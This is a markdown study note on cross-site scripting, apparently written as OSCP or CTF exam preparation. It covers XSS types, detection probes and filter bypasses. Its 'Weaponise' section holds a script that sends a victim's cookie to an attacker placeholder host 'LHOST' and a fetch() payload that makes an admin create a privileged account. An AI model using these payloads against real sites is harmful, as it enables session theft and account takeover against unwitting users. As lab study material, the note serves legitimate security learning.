---
tags: [web]
---
# Cross-Site Scripting (XSS)

> Injecting JavaScript that runs in another user's browser. On OSCP it matters mainly for **client-side /
> "the admin bot clicks your link"** scenarios — stealing sessions or forcing admin actions.
> Related: [[Web MOC]] · [[Authentication Attacks]] · [[Server-Side Template Injection]]

## The mechanism
The app reflects/stores your input into a page without encoding it, so your `<script>` executes in the victim's
browser with *their* session. Note: XSS runs in the **browser**, not on the server — for server-side code exec
you want [[Command Injection]] or [[Server-Side Template Injection]], which can *look* similar.

## Types
- **Reflected** — payload in the request, echoed in the response. Needs the victim to open your crafted link.
- **Stored** — payload saved (comment, profile, ticket) and served to whoever views it (e.g. an admin). The
  strongest for CTF because a bot/admin will view it.
- **DOM-based** — client-side JS writes your input into the DOM unsafely. Read the JS.

## Detect
Inject into every reflected field and see if it renders as HTML/JS:
```
<script>alert(1)</script>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
{{7*7}}                              # if this becomes 49 → SSTI, not XSS
```
View source to see the exact context (inside a tag? an attribute? a JS string?) — the context dictates the
break-out payload.

## Weaponise (the OSCP-relevant part)
When a scenario says an admin/bot will visit a page you control:
- **Steal their cookie/session:**
  ```html
  <script>new Image().src='http://LHOST/c?='+document.cookie</script>
  ```
  Catch with `python3 -m http.server` / `nc -lvnp 80`, then replace your cookie → become admin.
  → [[Authentication Attacks]]
- **Force an admin action** (create a user, change a password, hit an admin-only endpoint) via `fetch()`:
  ```html
  <script>fetch('/admin/createUser?user=me&pass=me&role=admin')</script>
  ```
- **Exfil page content** the bot can see (CSRF tokens, internal admin pages) back to your server.

## Delivering it
- Stored: plant it where the admin will look (support ticket, comment, profile name).
- Reflected: send the crafted URL through whatever channel the box models (contact form → "support reviews it").

## Filter bypasses (brief)
- Tag blocked → event handlers: `<img src=x onerror=...>`, `<svg onload=...>`, `<body onload=...>`.
- Keyword filtering → case/encoding: `<ScRiPt>`, HTML entities, `String.fromCharCode`, `eval(atob('...'))`.
- CSP present → look for allowed sources / JSONP / dangling markup; often too hard for OSCP time budget.

## Pitfalls  #rabbit-hole
- Spending time on XSS when there's no client/bot to trigger it — pure XSS with no victim rarely advances an
  OSCP box. Confirm a viewer exists first.
- Confusing XSS (browser) with SSTI/command injection (server). Test `{{7*7}}` and shell metacharacters too.
- Cookie is `HttpOnly` → theft via JS fails; pivot to forcing actions with `fetch()` instead.
